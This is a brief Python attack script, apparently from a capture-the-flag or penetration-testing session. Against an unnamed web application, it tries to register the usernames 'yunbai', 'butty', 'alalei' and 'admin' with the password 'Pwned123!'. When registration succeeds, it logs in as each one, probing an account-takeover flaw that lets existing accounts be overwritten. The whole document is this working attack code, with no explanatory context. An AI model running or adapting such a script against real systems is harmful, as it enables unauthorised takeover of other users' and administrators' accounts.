from h import S, txt
import re
def body(b): 
    t=txt(b); t=re.sub(r"(?is)<style.*?</style>","",t); t=re.sub(r"(?s)<[^>]+>","\n",t)
    return "\n".join(l.strip() for l in t.split("\n") if l.strip())
for name in ["yunbai","butty","alalei","admin"]:
    s=S()
    st,hd,bd=s.post("/register",{"username":name,"password":"Pwned123!","password2":"Pwned123!"})
    print("REG",name,st,hd.get("Location"),"|",body(bd)[:160].replace("\n"," / "))
    if st==302:
        st2,hd2,bd2=s.post("/login",{"username":name,"password":"Pwned123!"})
        print("   LOGIN",name,st2,hd2.get("Location"))
